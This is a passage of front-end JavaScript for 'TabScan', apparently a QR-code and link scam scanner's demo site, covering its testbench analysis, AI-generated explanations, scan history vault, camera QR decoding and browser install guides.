        ["ZIP Export", "Includes CSV, JSON & history"],
        ["Cloud Uploads", "None — stays on your computer"],
        ["One-Click Open", "Launch checked links directly"],
      ],
    },
  ];

  function initTechDial() {
    const shell = $("tech-dial-shell");
    const nodesWrap = $("tech-dial-nodes");
    const ring = $("tech-dial-ring");
    if (!shell || !nodesWrap || !ring) return;

    const nodes = Array.from(nodesWrap.querySelectorAll(".dial-node"));
    const count = nodes.length;
    const radius = 122;
    const stepDeg = 360 / count;
    let currentIdx = 0;
    let currentRot = -stepDeg / 2; // -30deg centers the 60deg lime wedge behind node 0 at 12 o'clock
    let wheelAccum = 0;
    let lastWheelAt = 0;

    nodes.forEach((node, idx) => {
      const deg = idx * stepDeg - 90;
      const rad = (deg * Math.PI) / 180;
      const x = 155 + Math.cos(rad) * radius;
      const y = 155 + Math.sin(rad) * radius;
      node.style.left = `${x.toFixed(1)}px`;
      node.style.top = `${y.toFixed(1)}px`;
      node.addEventListener("click", () => selectTechLayer(idx));
    });

    function selectTechLayer(idx, forcedDir = 0) {
      const nextIdx = ((idx % count) + count) % count;
      let stepDelta = forcedDir;
      if (!stepDelta) {
        stepDelta = nextIdx - currentIdx;
        if (stepDelta > count / 2) stepDelta -= count;
        if (stepDelta < -count / 2) stepDelta += count;
      }

      currentIdx = nextIdx;
      state.activeTechIdx = nextIdx;
      currentRot += stepDelta * stepDeg;

      const layer = TECH_LAYERS[nextIdx];
      nodes.forEach((n, i) => n.classList.toggle("is-active", i === nextIdx));
      ring.style.setProperty("--dial-rot", `${currentRot}deg`);

      $("dial-center-tag").textContent = layer.tag;
      $("dial-center-title").textContent = layer.shortTitle;
      $("tech-layer-badge").textContent = layer.badge;
      $("tech-layer-file").textContent = layer.file;
      $("tech-detail-title").textContent = layer.title;
      $("tech-detail-desc").textContent = layer.desc;

      $("tech-specs-grid").innerHTML = layer.specs
        .map(
          ([label, val]) =>
            `<div class="tech-spec-box"><span>${escapeHtml(label)}</span><strong>${escapeHtml(val)}</strong></div>`,
        )
        .join("");
    }

    $("dial-prev-btn")?.addEventListener("click", () => selectTechLayer(currentIdx - 1, -1));
    $("dial-next-btn")?.addEventListener("click", () => selectTechLayer(currentIdx + 1, 1));

    shell.addEventListener(
      "wheel",
      (e) => {
        const rawDelta = Math.abs(e.deltaX) > Math.abs(e.deltaY) ? e.deltaX : e.deltaY;
        if (Math.abs(rawDelta) < 2) return;
        e.preventDefault();
        const now = performance.now();
        if (now - lastWheelAt > 260) wheelAccum = 0;
        lastWheelAt = now;
        wheelAccum += rawDelta;
        if (Math.abs(wheelAccum) >= 24) {
          const dir = wheelAccum > 0 ? 1 : -1;
          wheelAccum = 0;
          selectTechLayer(currentIdx + dir, dir);
        }
      },
      { passive: false },
    );

    ring.style.setProperty("--dial-rot", `${currentRot}deg`);
    selectTechLayer(0, 0);
  }

  /* ==========================================================================
     5. INTEGRATED LIVE TESTBENCH (Real TabScanEngine + TabScanQrLibs)
     ========================================================================== */
  function saveDemoState() {
    try {
      localStorage.setItem(
        STORAGE_KEY,
        JSON.stringify({
          onlineModel: state.onlineModel,
          patterns: state.patterns.slice(0, 60),
          allowlistDomains: state.allowlistDomains.slice(0, 40),
          history: state.history.slice(0, 30),
        }),
      );
    } catch {
      // Ignore private browsing storage restrictions.
    }
  }

  function seedTestbenchState(forceReset = false) {
    if (!Engine) return;
    if (!forceReset) {
      try {
        const raw = localStorage.getItem(STORAGE_KEY);
        if (raw) {
          const parsed = JSON.parse(raw);
          if (parsed?.onlineModel && Array.isArray(parsed?.history) && parsed.history.length > 0) {
            state.onlineModel = parsed.onlineModel;
            state.patterns = Array.isArray(parsed.patterns) ? parsed.patterns : [];
            state.allowlistDomains = Array.isArray(parsed.allowlistDomains) ? parsed.allowlistDomains : [];
            state.history = parsed.history;
            return;
          }
        }
      } catch {
        // Fall through to clean seed.
      }
    }

    state.onlineModel = Engine.createEmptyOnlineModel();
    state.patterns = [];
    state.allowlistDomains = [];
    state.history = [];

    const seeds = [
      { source: "qr", rawContent: PRESETS["chatgpt-qr"].payload, anchorText: "" },
      { source: "link", rawContent: PRESETS["paypal-spoof"].payload, anchorText: PRESETS["paypal-spoof"].anchor },
      { source: "qr", rawContent: PRESETS["upi-scam"].payload, anchorText: "" },
      { source: "qr", rawContent: PRESETS["wifi-open"].payload, anchorText: "" },
      { source: "link", rawContent: PRESETS["safe-google"].payload, anchorText: "Google Search" },
    ];

    for (const item of seeds) {
      const base = Engine.analyzeScan(
        { ...item, allowlistDomains: state.allowlistDomains },
        state.onlineModel,
      );
      const looped = Engine.applyLoopingFeedback(
        base,
        state.patterns,
        state.allowlistDomains,
        state.onlineModel,
      );
      state.patterns = looped.updatedPatterns;
      state.onlineModel = looped.updatedModel;
      state.history.push({ ...looped.analysis, lastSeenAt: Date.now() });
    }
    saveDemoState();
  }

  function updateLoopStatusChip() {
    const chip = $("tb-loop-chip");
    if (!chip) return;
    chip.textContent = `Learned: ${state.onlineModel.totalObserved || 0} scans \u2022 ${state.patterns.length} scam patterns`;
  }

  function recordAndAnalyze(input) {
    if (!Engine) return null;
    const base = Engine.analyzeScan(
      { ...input, allowlistDomains: state.allowlistDomains },
      state.onlineModel,
    );
    const looped = Engine.applyLoopingFeedback(
      base,
      state.patterns,
      state.allowlistDomains,
      state.onlineModel,
    );
    state.patterns = looped.updatedPatterns;
    state.onlineModel = looped.updatedModel;

    const stamped = { ...looped.analysis, lastSeenAt: Date.now() };
    const dupIdx = state.history.findIndex(
      (item) => item.rawContent === stamped.rawContent && item.source === stamped.source,
    );
    if (dupIdx >= 0) state.history.splice(dupIdx, 1);
    state.history.unshift(stamped);
    if (state.history.length > 40) state.history.length = 40;

    saveDemoState();
    updateLoopStatusChip();
    renderVaultReplica();
    return stamped;
  }

  function switchTestbenchTab(tabKey) {
    document.querySelectorAll("[data-tb-tab]").forEach((btn) => {
      const active = btn.dataset.tbTab === tabKey;
      btn.classList.toggle("is-active", active);
      btn.setAttribute("aria-selected", String(active));
    });
    document.querySelectorAll("[data-tb-pane]").forEach((pane) => {
      pane.hidden = pane.dataset.tbPane !== tabKey;
    });
  }

  function setSandboxMode(mode) {
    state.sandboxMode = mode;
    $("tb-mode-qr")?.classList.toggle("is-active", mode === "qr");
    $("tb-mode-link")?.classList.toggle("is-active", mode === "link");
  }

  let explainReqSeq = 0;
  let autoExplainTimer = null;

  function buildExplainPrompt(analysis) {
    const verdictWord = verdictLabel(analysis.verdict);
    const topFindings = (analysis.reasons || [])
      .slice(0, 3)
      .map((r) => `${r.title}: ${r.detail}`)
      .join(" | ");
    return [
      `Source: ${analysis.source === "qr" ? "QR Code" : "Web Link"}`,
      `Verdict: ${verdictWord} (Safety Score: ${analysis.score}/100${analysis.mlAssessment ? `, ML Risk: ${analysis.mlAssessment.scamProbability}%` : ""})`,
      `Payload Type: ${analysis.payload?.label || "URL"}`,
      `Content: ${String(analysis.rawContent || "").slice(0, 320)}`,
      analysis.resolvedUrl && analysis.resolvedUrl !== analysis.payload?.url
        ? `Redirects To: ${analysis.resolvedUrl.slice(0, 220)}`
        : "",
      analysis.repeatScamMatch?.matched ? `Past Scam Match: ${analysis.repeatScamMatch.explanation}` : "",
      topFindings ? `Detected Findings: ${topFindings}` : "Detected Findings: Clean profile",
      "",
      "Explain in 1 to 2 simple, everyday sentences what this opens and whether it is safe, suspicious, or unsafe.",
    ]
      .filter(Boolean)
      .join("\n");
  }

  async function requestNvidiaExplanation(analysis, { immediate = false } = {}) {
    if (!analysis || !Engine) return;
    const summaryEl = $("tb-ai-summary");
    const badgeEl = $("tb-ai-badge");
    const btn = $("tb-explain-btn");
    if (!summaryEl) return;

    const seq = ++explainReqSeq;
    const fallback = Engine.localSimpleSummary(analysis);
    const selectedModel = $("tb-nvidia-model")?.value || LINKED_NVIDIA_MODELS[0].id;
    const customKey = ($("tb-nvidia-key")?.value || "").trim();

    if (immediate) {
      summaryEl.textContent = fallback;
    }
    if (badgeEl) badgeEl.textContent = "NVIDIA AI thinking...";
    if (btn && immediate) {
      btn.disabled = true;
      btn.textContent = "Thinking...";
    }

    try {
      const res = await fetch("/api/explain", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          model: selectedModel,
          apiKey: customKey || undefined,
          prompt: buildExplainPrompt(analysis),
        }),
      });
      if (seq !== explainReqSeq) return;

      if (res.ok) {
        const data = await res.json();
        if (seq !== explainReqSeq) return;
        if (data?.ok && data.summary) {
          summaryEl.textContent = data.summary;
          if (badgeEl) {
            const shortModel = (data.model || selectedModel).split("/").pop();
            badgeEl.textContent = `NVIDIA AI \u2022 ${shortModel}`;
          }
          return;
        }
      }

      if (customKey) {
        const direct = await Engine.summarizeScan(analysis, { apiKey: customKey, model: selectedModel });
        if (seq !== explainReqSeq) return;
        summaryEl.textContent = direct.summary;
        if (badgeEl) {
          badgeEl.textContent = direct.provider === "nvidia_ai" ? "NVIDIA AI" : "Local Summary";
        }
        return;
      }

      summaryEl.textContent = fallback;
      if (badgeEl) badgeEl.textContent = "Local Summary";
    } catch {
      if (seq !== explainReqSeq) return;
      summaryEl.textContent = fallback;
      if (badgeEl) badgeEl.textContent = "Local Summary";
    } finally {
      if (seq === explainReqSeq && btn) {
        btn.disabled = false;
        btn.textContent = "Explain Simply";
      }
    }
  }

  function renderAnalysisOutput(analysis) {
    if (!analysis || !Engine) return;
    state.currentAnalysis = analysis;

    const qrCard = $("tb-qr-preview-card");
    const qrCanvas = $("tb-qr-canvas");
    if (qrCard && qrCanvas) {
      qrCard.hidden = state.sandboxMode !== "qr";
      if (state.sandboxMode === "qr" && QrLibs?.qrToCanvas) {
        QrLibs.qrToCanvas(qrCanvas, analysis.rawContent || "https://www.google.com/", 124);
      }
    }

    const badge = $("tb-verdict-badge");
    badge.className = `verdict-pill ${analysis.verdict}`;
    badge.textContent = verdictLabel(analysis.verdict);

    $("tb-headline").textContent = analysis.headline;
    $("tb-score-num").textContent = `${analysis.score} / 100`;
    $("tb-target-url").textContent = analysis.resolvedUrl || analysis.displayTarget || analysis.rawContent;

    const ml = analysis.mlAssessment || {
      modelVersion: Engine.MODEL_VERSION,
      scamProbability: Math.max(4, 100 - analysis.score),
      confidence: "High",
    };
    const prob = Math.min(100, Math.max(0, Math.round(ml.scamProbability)));
    const confText = typeof ml.confidence === "number" ? `${ml.confidence}% confidence` : (ml.confidence || "High confidence");
    $("tb-model-ver").textContent = ml.modelVersion || Engine.MODEL_VERSION;
    $("tb-ml-prob").textContent = `${prob}%`;
    $("tb-ml-conf").textContent = confText;

    const fill = $("tb-risk-fill");
    fill.style.width = `${prob}%`;
    fill.className = `risk-fill ${analysis.verdict}`;

    const fields = Object.entries(analysis.payload?.fields || {});
    $("tb-decoded-list").innerHTML = fields.length
      ? fields
          .map(
            ([k, v]) =>
              `<div class="decoded-row"><span>${escapeHtml(k)}</span><code>${escapeHtml(v)}</code></div>`,
          )
          .join("")
      : `<div class="decoded-row"><span>Payload Type</span><code>${escapeHtml(analysis.payload?.label || "URL")}</code></div>`;

    const reasonsEl = $("tb-reasons-list");
    reasonsEl.innerHTML = analysis.reasons?.length
      ? analysis.reasons
          .map(
            (r) =>
              `<li class="reason-item sev-${escapeHtml(r.severity || "medium")}"><strong>${escapeHtml(r.title)}</strong><span>${escapeHtml(r.detail)}</span></li>`,
          )
          .join("")
      : `<li class="reason-item sev-safe"><strong>Clean signal profile</strong><span>Passed all TabScan-ML-v3.0 lexical, hosting, and transport checks.</span></li>`;

    $("tb-ai-summary").textContent = Engine.localSimpleSummary(analysis);
    if ($("tb-ai-badge")) $("tb-ai-badge").textContent = "NVIDIA AI...";

    const openBtn = $("tb-open-btn");
    if (openBtn) openBtn.disabled = !getOpenableTarget(analysis);

    if (autoExplainTimer) window.clearTimeout(autoExplainTimer);
    autoExplainTimer = window.setTimeout(() => {
      requestNvidiaExplanation(analysis, { immediate: false });
    }, 140);
  }

  function runTestbenchAnalysis() {
    const payloadInput = $("tb-payload-input");
    if (!payloadInput || !Engine) return;
    const raw = (payloadInput.value || "").trim();
    if (!raw) return;
    const anchorText = ($("tb-anchor-input")?.value || "").trim();
    const analysis = recordAndAnalyze({
      source: state.sandboxMode,
      rawContent: raw,
      anchorText,
    });
    renderAnalysisOutput(analysis);
  }

  function renderTrustChips() {
    const wrap = $("vault-trust-chips");
    if (!wrap) return;
    if (!state.allowlistDomains.length) {
      wrap.innerHTML = `<span style="font-size:0.74rem;color:var(--muted);">No custom trusted domains added yet.</span>`;
      return;
    }
    wrap.innerHTML = state.allowlistDomains
      .map(
        (dom) =>
          `<span class="allowlist-chip">${escapeHtml(dom)} <button type="button" data-remove-trust="${escapeHtml(dom)}" aria-label="Remove ${escapeHtml(dom)}">&times;</button></span>`,
      )
      .join("");
    wrap.querySelectorAll("[data-remove-trust]").forEach((btn) => {
      btn.addEventListener("click", () => {
        const target = btn.dataset.removeTrust;
        state.allowlistDomains = state.allowlistDomains.filter((d) => d !== target);
        saveDemoState();
        renderTrustChips();
        runTestbenchAnalysis();
      });
    });
  }

  async function summarizeAllScans() {
    const bodyEl = $("vault-digest-body");
    const btn = $("vault-summarize-btn");
    if (!bodyEl) return;

    const all = state.history;
    const safeCount = all.filter((i) => i.verdict === "safe").length;
    const cautionCount = all.filter((i) => i.verdict === "caution").length;
    const dangerCount = all.filter((i) => i.verdict === "dangerous").length;
    const qrCount = all.filter((i) => i.source === "qr").length;
    const linkCount = all.length - qrCount;

    const fallback =
      all.length === 0
        ? "No QR codes or links scanned yet."
        : `Scanned ${all.length} items (${qrCount} QR codes, ${linkCount} links): ${safeCount} safe, ${cautionCount} suspicious, and ${dangerCount} unsafe.${
            dangerCount > 0 ? " Avoid opening unsafe items until you verify them." : " Everything looks clean!"
          }`;

    bodyEl.textContent = fallback;
    if (all.length === 0) return;

    if (btn) {
      btn.disabled = true;
      btn.textContent = "Summarizing...";
    }

    try {
      const selectedModel = $("tb-nvidia-model")?.value || LINKED_NVIDIA_MODELS[0].id;
      const customKey = ($("tb-nvidia-key")?.value || "").trim();
      const lines = all.slice(0, 12).map((item, idx) => `${idx + 1}. [${verdictLabel(item.verdict)} ${item.score}/100] ${item.displayTarget || item.rawContent}`);
      const res = await fetch("/api/explain", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          model: selectedModel,
          apiKey: customKey || undefined,
          prompt: `Summarize these ${all.length} scanned items (${safeCount} safe, ${cautionCount} suspicious, ${dangerCount} unsafe) in 2 simple everyday sentences:\n${lines.join("\n")}`,
        }),
      });
      if (res.ok) {
        const data = await res.json();
        if (data?.ok && data.summary) {
          bodyEl.textContent = data.summary;
        }
      }
    } catch {
      // Keep local fallback digest.
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Summarize All Scans";
      }
    }
  }

  function renderVaultReplica() {
    const listEl = $("vault-history-list");
    if (!listEl) return;

    const all = state.history;
    const safeList = all.filter((x) => x.verdict === "safe");
    const cautionList = all.filter((x) => x.verdict === "caution");
    const dangerList = all.filter((x) => x.verdict === "dangerous");

    $("vault-count-all").textContent = String(all.length);
    $("vault-count-safe").textContent = String(safeList.length);
    $("vault-count-caution").textContent = String(cautionList.length);
    $("vault-count-dangerous").textContent = String(dangerList.length);

    const bytesUsed = new Blob([JSON.stringify({ history: all, patterns: state.patterns, onlineModel: state.onlineModel })]).size;
    const kbLabel = `${Math.max(1, Math.round(bytesUsed / 1024))} KB / 500 MB`;
    if ($("vault-used-label")) $("vault-used-label").textContent = kbLabel;
    if ($("vault-quota-fill")) $("vault-quota-fill").style.width = `${Math.max(3, Math.min(100, (bytesUsed / (500 * 1024 * 1024)) * 100 * 400)).toFixed(1)}%`;

    document.querySelectorAll("[data-verdict-filter]").forEach((btn) => {
      btn.classList.toggle("is-active", btn.dataset.verdictFilter === state.vaultFilter);
    });
    document.querySelectorAll("[data-source-filter]").forEach((btn) => {
      btn.classList.toggle("is-active", btn.dataset.sourceFilter === state.vaultSourceFilter);
    });

    const q = state.vaultSearch.trim().toLowerCase();
    const filtered = all.filter((item) => {
      if (state.vaultFilter !== "all" && item.verdict !== state.vaultFilter) return false;
      if (state.vaultSourceFilter !== "all" && item.source !== state.vaultSourceFilter) return false;
      if (q) {
        const hay = `${item.rawContent} ${item.displayTarget} ${item.headline}`.toLowerCase();
        if (!hay.includes(q)) return false;
      }
      return true;
    });

    renderTrustChips();

    if (!filtered.length) {
      listEl.innerHTML = `<div style="padding:20px;text-align:center;color:var(--muted);font-size:0.86rem;">No scanned records match this filter.</div>`;
      return;
    }

    listEl.innerHTML = filtered
      .slice(0, 16)
      .map((item, idx) => {
        const openable = Boolean(getOpenableTarget(item));
        const kind = item.source === "qr" ? "QR" : "LINK";
        return `
          <div class="history-row">
            <div class="history-row-meta">
              <div style="display:flex;align-items:center;gap:8px;flex-wrap:wrap;">
                <span class="verdict-pill ${escapeHtml(item.verdict)}">${escapeHtml(verdictLabel(item.verdict))} &bull; ${item.score}</span>
                <span class="mono" style="font-size:0.68rem;color:var(--muted);">${kind}</span>
                <strong style="font-size:0.86rem;">${escapeHtml(item.headline)}</strong>
              </div>
              <div class="history-row-url">${escapeHtml(item.displayTarget || item.rawContent)}</div>
            </div>
            <button type="button" class="tb-btn lime" data-vault-open-idx="${idx}" ${openable ? "" : "disabled"}>Open</button>
          </div>
        `;
      })
      .join("");

    listEl.querySelectorAll("[data-vault-open-idx]").forEach((btn) => {
      btn.addEventListener("click", () => {
        const item = filtered[Number(btn.dataset.vaultOpenIdx)];
        if (item) openTargetSafely(item);
      });
    });
  }

  function initTestbench() {
    if (!Engine || !$("tb-payload-input")) return;

    seedTestbenchState(false);
    updateLoopStatusChip();
    renderVaultReplica();

    const modelSel = $("tb-nvidia-model");
    if (modelSel) {
      modelSel.innerHTML = LINKED_NVIDIA_MODELS.map(
        (m) => `<option value="${escapeHtml(m.id)}">${escapeHtml(m.label)}</option>`,
      ).join("");
      modelSel.addEventListener("change", () => {
        if (state.currentAnalysis) {
          requestNvidiaExplanation(state.currentAnalysis, { immediate: true });
        }
      });
    }

    document.querySelectorAll("[data-tb-tab]").forEach((btn) => {
      btn.addEventListener("click", () => switchTestbenchTab(btn.dataset.tbTab));
    });

    $("tb-mode-qr")?.addEventListener("click", () => {
      setSandboxMode("qr");
      runTestbenchAnalysis();
    });
    $("tb-mode-link")?.addEventListener("click", () => {
      setSandboxMode("link");
      runTestbenchAnalysis();
    });

    document.querySelectorAll("[data-preset]").forEach((btn) => {
      btn.addEventListener("click", () => {
        const preset = PRESETS[btn.dataset.preset];
        if (!preset) return;
        setSandboxMode(preset.mode);
        $("tb-payload-input").value = preset.payload;
        $("tb-anchor-input").value = preset.anchor || "";
        runTestbenchAnalysis();
      });
    });

    $("tb-analyze-btn")?.addEventListener("click", runTestbenchAnalysis);
    $("tb-reset-btn")?.addEventListener("click", () => {
      const def = PRESETS["chatgpt-qr"];
      setSandboxMode(def.mode);
      $("tb-payload-input").value = def.payload;
      $("tb-anchor-input").value = "";
      runTestbenchAnalysis();
    });

    $("tb-open-btn")?.addEventListener("click", () => {
      if (state.currentAnalysis) openTargetSafely(state.currentAnalysis);
    });

    $("tb-scam-btn")?.addEventListener("click", () => {
      if (!state.currentAnalysis) return;
      const res = Engine.applyUserFeedback(
        state.currentAnalysis,
        "confirmed_scam",
        state.patterns,
        state.onlineModel,
      );
      state.patterns = res.updatedPatterns;
      state.onlineModel = res.updatedModel;
      const idx = state.history.findIndex((h) => h.rawContent === res.updatedAnalysis.rawContent);
      if (idx >= 0) state.history[idx] = res.updatedAnalysis;
      saveDemoState();
      updateLoopStatusChip();
      renderAnalysisOutput(res.updatedAnalysis);
      renderVaultReplica();
      $("tb-loop-feedback-msg").textContent = "Saved! TabScan will watch out for similar scam tricks automatically.";
    });

    $("tb-safe-btn")?.addEventListener("click", () => {
      if (!state.currentAnalysis) return;
      const res = Engine.applyUserFeedback(
        state.currentAnalysis,
        "false_positive",
        state.patterns,
        state.onlineModel,
      );
      state.patterns = res.updatedPatterns;
      state.onlineModel = res.updatedModel;
      let host = "";
      try {
        host = new URL(res.updatedAnalysis.resolvedUrl || res.updatedAnalysis.payload?.url || "").hostname;
      } catch {
        host = "";
      }
      if (host && !state.allowlistDomains.includes(host)) {
        state.allowlistDomains.push(host);
      }
      const idx = state.history.findIndex((h) => h.rawContent === res.updatedAnalysis.rawContent);
      if (idx >= 0) state.history[idx] = res.updatedAnalysis;
      saveDemoState();
      updateLoopStatusChip();
      renderAnalysisOutput(res.updatedAnalysis);
      renderVaultReplica();
      $("tb-loop-feedback-msg").textContent = host
        ? `Marked safe — "${host}" added to your trusted sites.`
        : "Marked safe and updated TabScan's safe memory.";
    });

    $("tb-explain-btn")?.addEventListener("click", () => {
      if (!state.currentAnalysis) return;
      requestNvidiaExplanation(state.currentAnalysis, { immediate: true });
    });

    // Vault tab controls
    document.querySelectorAll("[data-verdict-filter]").forEach((btn) => {
      btn.addEventListener("click", () => {
        state.vaultFilter = btn.dataset.verdictFilter || "all";
        renderVaultReplica();
      });
    });

    document.querySelectorAll("[data-source-filter]").forEach((btn) => {
      btn.addEventListener("click", () => {
        state.vaultSourceFilter = btn.dataset.sourceFilter || "all";
        renderVaultReplica();
      });
    });

    $("vault-summarize-btn")?.addEventListener("click", () => {
      summarizeAllScans();
    });

    const addTrustDomain = () => {
      const inp = $("vault-trust-input");
      if (!inp) return;
      let host = inp.value.trim().toLowerCase().replace(/^https?:\/\//, "").split(/[/?#]/)[0].replace(/^www\./, "");
      if (!host) return;
      if (!state.allowlistDomains.includes(host)) {
        state.allowlistDomains.push(host);
        saveDemoState();
      }
      inp.value = "";
      renderTrustChips();
      runTestbenchAnalysis();
    };
    $("vault-trust-add-btn")?.addEventListener("click", addTrustDomain);
    $("vault-trust-input")?.addEventListener("keydown", (e) => {
      if (e.key === "Enter") addTrustDomain();
    });

    $("vault-search-input")?.addEventListener("input", (e) => {
      state.vaultSearch = e.target.value || "";
      renderVaultReplica();
    });

    $("vault-export-zip-btn")?.addEventListener("click", () => {
      const zipBytes = Engine.buildVaultZip({
        history: state.history,
        patterns: state.patterns,
        storageStatus: { engine: "IndexedDB Local Vault (Demo)", usedEntries: state.history.length },
        mlModel: state.onlineModel,
      });
      downloadBlob(new Blob([zipBytes], { type: "application/zip" }), "tabscan-vault-export.zip");
    });

    $("vault-export-json-btn")?.addEventListener("click", () => {
      const json = JSON.stringify(
        {
          exportedAt: new Date().toISOString(),
          modelVersion: Engine.MODEL_VERSION,
          onlineModel: state.onlineModel,
          patterns: state.patterns,
          history: state.history,
        },
        null,
        2,
      );
      downloadBlob(new Blob([json], { type: "application/json" }), "tabscan-vault-export.json");
    });

    $("vault-clear-btn")?.addEventListener("click", () => {
      seedTestbenchState(true);
      updateLoopStatusChip();
      renderVaultReplica();
      runTestbenchAnalysis();
    });

    // Camera & Photo QR Scanner
    initCameraTab();

    // Run initial analysis
    runTestbenchAnalysis();
  }

  function initCameraTab() {
    const video = $("cam-video");
    const canvas = $("cam-canvas");
    if (!video || !canvas || !QrLibs) return;
    const ctx = canvas.getContext("2d", { willReadFrequently: true });

    async function decodeDual(w, h) {
      if ("BarcodeDetector" in window) {
        try {
          if (!state.camDetector) {
            state.camDetector = new window.BarcodeDetector({ formats: ["qr_code"] });
          }
          const codes = await state.camDetector.detect(canvas);
          if (codes?.length && codes[0].rawValue) return codes[0].rawValue;
        } catch {
          // Fallback to jsQR below.
        }
      }
      const imgData = ctx.getImageData(0, 0, w, h);
      return QrLibs.decodeQrRgba(imgData.data, w, h, { inversionAttempts: "attemptBoth" });
    }

    function renderCamRecent() {
      const wrap = $("cam-recent-list");
      if (!wrap) return;
      if (!state.camRecent.length) {
        wrap.innerHTML = `<div style="font-size:0.8rem;color:var(--muted);">Decoded QR results appear here with one-click Open.</div>`;
        return;
      }
      wrap.innerHTML = state.camRecent
        .map((item, idx) => {
          const openable = Boolean(getOpenableTarget(item));
          return `
            <div class="history-row" style="padding:8px 10px;">
              <div class="history-row-meta">
                <span class="verdict-pill ${escapeHtml(item.verdict)}">${escapeHtml(verdictLabel(item.verdict))}</span>
                <div class="history-row-url">${escapeHtml(item.displayTarget || item.rawContent)}</div>
              </div>
              <button type="button" class="tb-btn lime" style="padding:5px 11px;font-size:0.72rem;" data-cam-open="${idx}" ${openable ? "" : "disabled"}>Open</button>
            </div>
          `;
        })
        .join("");
      wrap.querySelectorAll("[data-cam-open]").forEach((btn) => {
        btn.addEventListener("click", () => {
          const item = state.camRecent[Number(btn.dataset.camOpen)];
          if (item) openTargetSafely(item);
        });
      });
    }

    function handleDecoded(raw) {
      const now = Date.now();
      if (!raw || (raw === state.camLastRaw && now - state.camLastScanAt < 2500)) return;
      state.camLastRaw = raw;
      state.camLastScanAt = now;

      const analysis = recordAndAnalyze({ source: "qr", rawContent: raw });
      if (!analysis) return;
      state.currentCamAnalysis = analysis;
      state.camRecent = [analysis, ...state.camRecent.filter((x) => x.rawContent !== raw)].slice(0, 6);

      const badge = $("cam-verdict-badge");
      badge.className = `verdict-pill ${analysis.verdict}`;
      badge.textContent = verdictLabel(analysis.verdict);
      $("cam-score").textContent = `${analysis.score} / 100`;
      $("cam-headline").textContent = analysis.headline;
      $("cam-target").textContent = analysis.resolvedUrl || analysis.displayTarget || analysis.rawContent;
      $("cam-open-btn").disabled = !getOpenableTarget(analysis);
      $("cam-status-pill").textContent = `Scanned: ${verdictLabel(analysis.verdict)}`;

      $("cam-reasons").innerHTML = (analysis.reasons || []).length
        ? analysis.reasons
            .slice(0, 4)
            .map(
              (r) =>
                `<li class="reason-item sev-${escapeHtml(r.severity || "medium")}"><strong>${escapeHtml(r.title)}</strong><span>${escapeHtml(r.detail)}</span></li>`,
            )
            .join("")
        : `<li class="reason-item sev-safe"><strong>Clean QR payload</strong><span>Passed TabScan-ML-v3.0 checks.</span></li>`;

      renderCamRecent();
    }

    function stopCam() {
      if (state.camTimer) {
        window.clearInterval(state.camTimer);
        state.camTimer = null;
      }
      if (state.camStream) {
        state.camStream.getTracks().forEach((t) => t.stop());
        state.camStream = null;
      }
      video.srcObject = null;
      $("cam-placeholder").hidden = false;
      $("cam-start-btn").disabled = false;
      $("cam-stop-btn").disabled = true;
      $("cam-status-pill").textContent = "Stopped";
    }

    $("cam-start-btn")?.addEventListener("click", async () => {
      if (!navigator.mediaDevices?.getUserMedia) {
        $("cam-status-pill").textContent = "Camera unavailable — use Upload QR Photo";
        return;
      }
      try {
        const stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: "environment", width: { ideal: 960 } },
          audio: false,
        });
        state.camStream = stream;
        video.srcObject = stream;
        await video.play();
        $("cam-placeholder").hidden = true;
        $("cam-start-btn").disabled = true;
        $("cam-stop-btn").disabled = false;
        $("cam-status-pill").textContent = "Scanning live video...";

        state.camTimer = window.setInterval(async () => {
          if (!video.videoWidth || !video.videoHeight) return;
          const scale = Math.min(1, 720 / Math.max(video.videoWidth, video.videoHeight));
          const w = Math.max(64, Math.round(video.videoWidth * scale));
          const h = Math.max(64, Math.round(video.videoHeight * scale));
          canvas.width = w;
          canvas.height = h;
          ctx.drawImage(video, 0, 0, w, h);
          const decoded = await decodeDual(w, h);
          if (decoded) handleDecoded(decoded);
        }, 320);
      } catch {
        $("cam-status-pill").textContent = "Camera blocked — try Upload QR Photo";
      }
    });

    $("cam-stop-btn")?.addEventListener("click", stopCam);

    $("cam-upload-input")?.addEventListener("change", (e) => {
      const file = e.target.files?.[0];
      if (!file) return;
      const reader = new FileReader();
      reader.onload = () => {
        const img = new Image();
        img.onload = async () => {
          const pad = 20;
          const scale = Math.min(1, 1100 / Math.max(img.width, img.height));
          const dw = Math.max(64, Math.round(img.width * scale));
          const dh = Math.max(64, Math.round(img.height * scale));
          canvas.width = dw + pad * 2;
          canvas.height = dh + pad * 2;
          ctx.fillStyle = "#ffffff";
          ctx.fillRect(0, 0, canvas.width, canvas.height);
          ctx.drawImage(img, pad, pad, dw, dh);
          let decoded = await decodeDual(canvas.width, canvas.height);
          if (!decoded) {
            canvas.width = dw;
            canvas.height = dh;
            ctx.drawImage(img, 0, 0, dw, dh);
            decoded = await decodeDual(dw, dh);
          }
          if (decoded) {
            handleDecoded(decoded);
          } else {
            $("cam-status-pill").textContent = "No readable QR found in image";
          }
        };
        img.src = String(reader.result || "");
      };
      reader.readAsDataURL(file);
      e.target.value = "";
    });

    $("cam-open-btn")?.addEventListener("click", () => {
      if (state.currentCamAnalysis) openTargetSafely(state.currentCamAnalysis);
    });

    renderCamRecent();
  }

  /* ==========================================================================
     6. DEDICATED MULTI-BROWSER DOWNLOADS PAGE LOGIC
     ========================================================================== */
  const BROWSER_GUIDES = {
    chrome: {
      name: "Google Chrome",
      url: "chrome://extensions",
      devNote: "Enable the Developer mode switch in the top-right corner of the extensions page.",
    },
    brave: {
      name: "Brave Browser",
      url: "brave://extensions",
      devNote: "Toggle Developer mode ON in the top-right corner of Brave's extensions page.",
    },
    edge: {
      name: "Microsoft Edge",
      url: "edge://extensions",
      devNote: "Turn on Developer mode in the left-hand sidebar (or top-right depending on Edge version).",
    },
    arc: {
      name: "Arc Browser",
      url: "arc://extensions",
      devNote: "Enable Developer mode in the top-right corner, then load the extracted TabScan folder.",
    },
    opera: {
      name: "Opera & Opera GX",
      url: "opera://extensions",
      devNote: "Enable Developer mode at the top-right of Opera's extensions manager, then click Load unpacked.",
    },
    vivaldi: {
      name: "Vivaldi",
      url: "vivaldi://extensions",
      devNote: "Enable Developer mode in the top-right of Vivaldi's extensions view and select the extracted folder.",
    },
  };

  function initDownloadsPage() {
    const guideBox = $("install-guide-box");
    if (!guideBox) return;

    function selectBrowser(key) {
